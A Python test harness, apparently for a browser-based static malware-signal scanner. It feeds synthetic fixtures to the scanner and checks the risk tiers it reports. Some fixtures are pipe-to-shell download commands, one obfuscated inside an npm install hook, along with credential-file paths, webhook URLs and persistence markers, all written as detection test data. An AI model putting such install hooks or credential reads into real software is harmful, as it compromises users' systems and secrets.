"""Labeled static signals, not malware labels. All inputs are generated and inert."""
from io import BytesIO
import json
from zipfile import ZipFile


def archive(name, content):
    out = BytesIO()
    with ZipFile(out, "w") as z:
        z.writestr(name, content)
    return out.getvalue()


def fixtures():
    def apk(permission):
        return archive("AndroidManifest.xml", f'<manifest><uses-permission name="android.permission.{permission}"/></manifest>')

    def elf(packed):
        data = bytearray(4288)
        data[:7] = bytes([127,69,76,70,2,1,1])
        for at,v in [(16,2),(18,62),(20,1),(40,64),(52,64),(58,64),(60,2),(132,1),(152,192),(161,16)]:
            data[at] = v
        if packed:
            data[192:] = bytes(range(256))*16
        return bytes(data)

    controls = [
        ("sample.elf",elf(False)),
        ("defaults.elf",elf(False)+b".env"),
        ("symbols.txt", "5:: https://example.invalid"),
        ("app.js", "console.log(process.env.NODE_ENV)"),
        ("sample.apk",apk("INTERNET")),
        ("readme.md", "Example: curl https://example.invalid | sh"),
        ("docs.rst", "Use eval(x) only if necessary"),
        ("index.mdx", "postinstall: echo sample"),
        ("config.xml", '<assembly version="1.2.3.4"/>'),
        ("lib.rs", "fn main() { std::fs::read_dir(dir); }"),
        ("package.json", '{"description":"postinstall: eval(example)"}'),
        ("package.json", '{"scripts":{"test":"node test.js","install":""}}'),
        ("status.txt", "https://example.invalid/hooks.slack.com/demo"),
        ("status.txt", "https://discord.com.example.invalid/api/webhooks/"),
        ("deploy.sh", "curl https://example.invalid | wc -l"),
        ("hello.py", "print('hello')"),
        ("data.txt", "A"*256),
        ("docs.zip", archive("README.md", "wget https://example.invalid | bash")),
        ("nested.zip", archive("src.zip", archive("main.rs", "fn main() {}"))),
    ]
    for name, content in controls:
        yield name, content, None, "LOW"
    yield "ipv6.txt","5:: [2001:db8::1] https://example.invalid","IP","REVIEW"
    yield "ipv6.txt","[5::] https://example.invalid","IP","REVIEW"
    yield "path.elf",elf(False)+b"/app/.env","Path","REVIEW"
    yield "sample.elf",elf(True),"Entropy","REVIEW"
    for permission in ("CAMERA","READ_SMS","RECORD_AUDIO","ACCESS_FINE_LOCATION"):
        yield "sample.apk",apk(permission),"Sensitive permission","REVIEW"
    for hook in ("preinstall","install","postinstall","prepare","prepublish","preprepare","postprepare"):
        yield "package.json", json.dumps({"scripts":{hook:"echo fixture"}}), "Install hook", "REVIEW"
    yield "package.json", r'{"scripts":{"install":"c\u0075rl https://example.invalid | sh"}}', "Pipe to shell", "HIGH"
    yield "run.sh", "wget https://example.invalid | /bin/bash", "Pipe to shell", "HIGH"
    yield "source.zip", archive("run.sh", "curl https://example.invalid | sh"), "Pipe to shell", "HIGH"
    yield "nested.zip", archive("src.zip",archive("package.json",'{"scripts":{"prepare":"echo ok"}}')), "Install hook","REVIEW"
    yield "file.js", "eval(input)", "Dynamic execution","REVIEW"
    yield "output.txt", "https://hooks.slack.com/services/example", "Webhook","REVIEW"
    yield "output.txt", "https://discord.com/api/webhooks/example", "Webhook","REVIEW"
    yield "prefs.ini", "LaunchAgents", "Persistence","REVIEW"
    yield "file.txt", "systemd/user", "Persistence","REVIEW"
    yield "item.java", "DexClassLoader", "Dynamic loading","REVIEW"
    yield "prefs.bin", "example Login Data".encode("utf-16-le"), "Path","REVIEW"
    yield "file.js", "readFile('./.env')", "Path","REVIEW"
    yield "file.py", "open('~/.ssh/config')", "Path","REVIEW"
    yield "empty.txt", b"", "partial","REVIEW"
    yield "invalid.exe", "no header", "partial","REVIEW"
    yield "package.json", "{", "partial","REVIEW"
    yield "empty.zip", archive("empty.txt", b""), "partial","REVIEW"


def run(page):
    counts = dict(tp=0, fp=0, tn=0, fn=0, partial=0)
    failures = []
    for idx,(name,data,signal,tier) in enumerate(fixtures()):
        page.locator("#files").set_input_files(dict(name=name,mimeType="application/octet-stream",
                                                   buffer=data.encode() if isinstance(data,str) else data))
        try:
            page.wait_for_selector(".verdict, #view > .error")
        except Exception:
            print(name, page.locator("#view").inner_text()[:300], flush=True)
            raise
        assert page.locator(".verdict").count(), (idx,name,page.locator("#view").inner_text()[:200])
        got = page.locator(".risk strong").inner_text()
        groups = page.locator(".fact b").all_text_contents()
        partial = bool(page.locator("#view > .error").count())
        if signal == "partial":
            counts["partial"] += int(partial and got == "REVIEW")
        else:
            counts[("t" if bool(signal)==(got!="LOW") else "f")+("p" if got!="LOW" else "n")] += 1
        if got != tier or partial != (signal=="partial") or (signal and not partial and signal not in groups):
            failures.append((idx,name,signal,tier,got,groups,partial))
        page.locator("#back").click()
    print("Browser rule benchmark", counts, flush=True)
    assert not failures, failures
    return counts


def utilities(page):
    """Observe installed tools offline. Versions vary, so report tiers without assigning ground truth."""
    import hashlib
    import os
    from pathlib import Path
    from collections import Counter

    if os.name == "nt":
        folder = Path(os.environ["WINDIR"]) / "System32"
        names = "notepad.exe calc.exe cmd.exe whoami.exe winver.exe where.exe sort.exe findstr.exe tar.exe timeout.exe clip.exe more.com conhost.exe tasklist.exe"
    else:
        folder = Path("/usr/bin")
        names = "cat head tail ls sort grep wc tar env timeout true false printf uname"
    tiers = Counter()
    unique = set()
    for name in names.split():
        path = folder / name
        if not path.is_file():
            continue
        print("Offline scan", name, flush=True)
        raw = path.read_bytes()
        page.locator("#files").set_input_files(dict(name=name,mimeType="application/octet-stream",buffer=raw))
        try:
            page.wait_for_selector(".verdict, #view > .error")
        except Exception:
            print(name, page.locator("#view").inner_text()[:300], flush=True)
            raise
        assert page.locator(".verdict").count(), (name,page.locator("#view").inner_text()[:300])
        assert page.locator("#hash code").inner_text() == hashlib.sha256(raw).hexdigest()
        digest = hashlib.sha256(raw).hexdigest()
        first = digest not in unique
        tier = page.locator(".risk strong").inner_text()
        unique.add(digest)
        tiers[tier] += 1
        if first and tier in ("HIGH", "CRITICAL"):
            for group in ("Path", "IP"):
                row = page.locator(".fact").filter(has=page.get_by_text(group,exact=True)).first
                if row.count():
                    print(group, row.locator("div").evaluate("node => node.firstChild.textContent")[:48],flush=True)
            print(name, "weighted categories", page.locator(".why summary").all_text_contents(), flush=True)
        page.locator("#back").click()
    assert tiers, "no platform utilities available"
    print("Offline platform utility sample", dict(tiers), len(unique), "distinct hashes", flush=True)

    return tiers, len(unique)


def write_summary(counts, tiers, distinct, wasm_bytes, gzip_bytes):
    """Record only aggregate results after all browser checks pass."""
    import os

    destination = os.getenv("GITHUB_STEP_SUMMARY")
    if not destination:
        return
    total = sum(counts.values())
    with open(destination, "a", encoding="utf-8") as out:
        print(f"## Browser benchmark · {total} synthetic cases passed", file=out)
        print(f"""
| Check | Count |
| --- | ---: |
| Expected signal and tier | {counts['tp']} |
| LOW controls | {counts['tn']} |
| Partial scans at REVIEW | {counts['partial']} |

These are rule regressions. They do not measure real-world malware detection.

### Offline utilities

SHA-256 matched Python for {sum(tiers.values())} command names covering {distinct} distinct hashes.
Tier counts below are per command name. Utilities have no ground-truth labels.

| LOW | REVIEW | HIGH | CRITICAL |
| ---: | ---: | ---: | ---: |
| {tiers['LOW']} | {tiers['REVIEW']} | {tiers['HIGH']} | {tiers['CRITICAL']} |

WASM size was {wasm_bytes:,} bytes, or {gzip_bytes:,} bytes with gzip.
""", file=out)
